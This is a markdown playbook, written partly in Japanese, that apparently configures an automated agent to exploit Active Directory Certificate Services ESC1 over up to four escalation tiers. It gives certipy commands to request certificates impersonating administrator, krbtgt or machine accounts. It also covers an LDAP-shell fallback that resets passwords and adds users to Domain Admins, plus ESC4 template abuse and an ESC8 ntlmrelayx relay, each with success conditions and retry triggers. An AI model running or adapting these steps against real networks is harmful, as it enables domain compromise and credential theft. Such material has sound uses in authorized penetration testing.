---
type: adcs_esc1
max_iterations: 4
---

# ADCS ESC1 Refinement Strategy

## Tier 1: Canonical certipy find + req + auth (administrator)

```
certipy find -u <low>@<domain> -p <pwd> -dc-ip <dc> -vulnerable -enabled
certipy req -u <low>@<domain> -p <pwd> -ca <ca> -template User \
  -upn administrator@<domain>
certipy auth -pfx administrator.pfx -dc-ip <dc>
```

**成功条件**: signal-a + signal-b + signal-c 全て true。
**次 tier トリガー**: req は通るが auth で TGT 取得失敗 (PKINIT 環境問題)。

## Tier 2: Different SAN strategies

```
# UPN 形式の代替
-upn 'administrator@corp.example.com'        # 標準
-upn 'krbtgt@corp.example.com'               # KRBTGT (DCSync 用)
-upn 'CORP$@corp.example.com'                # ドメイン機械アカウント
-upn 'CN=Administrator,CN=Users,DC=corp,...' # DN 形式

# DNS-SAN を試す (ESC1 が UPN 検証する場合)
certipy req ... -dns dc01.corp.example.com
```

**成功条件**: 別 SAN 形式で auth 成功 → TGT 取得。
**次 tier トリガー**: 全形式で auth 失敗。

## Tier 3: Schannel / LDAP shell fallback

```
# PKINIT が無効でも Schannel (LDAPS) で認証可能
certipy auth -pfx administrator.pfx -dc-ip <dc> -ldap-shell

# LDAP shell から:
# > set_user_pass <target_user> <new_pwd>
# > add_user_to_group <user> "Domain Admins"
```

**成功条件**: LDAP shell で特権操作成功。
**次 tier トリガー**: LDAP signing/channel binding で阻止。

## Tier 4: Other ESC paths (ESC2-ESC11)

```
# ESC1 が修復済みでも他の経路を試す
certipy find -vulnerable -enabled  # 出力から ESC2-ESC11 を順次選択

# ESC4 (Template ACL): writeproperty を悪用
certipy template -template <name> -save-old -configuration <new_xml>

# ESC8 (HTTP enrollment): ntlmrelayx へリレー
ntlmrelayx.py -t http://<adcs>/certsrv/certfnsh.asp --adcs --template DomainController
```

**成功条件**: 別 ESC 経路で証明書発行 → 高特権認証。
**尽きたら**: refuted_with_all_tiers。

## Tier Priority Rules

- **signal-i1 vulnerable_but_no_request** → Tier 1 を確実に実行
- **signal-i2 request_ok_auth_pending** → Tier 2 (SAN 変更) または LDAP shell
- **signal-i3 ldap_pkinit_disabled** → Tier 3 (Schannel)
- **environmental restriction** → Tier 4 (別 ESC 経路)
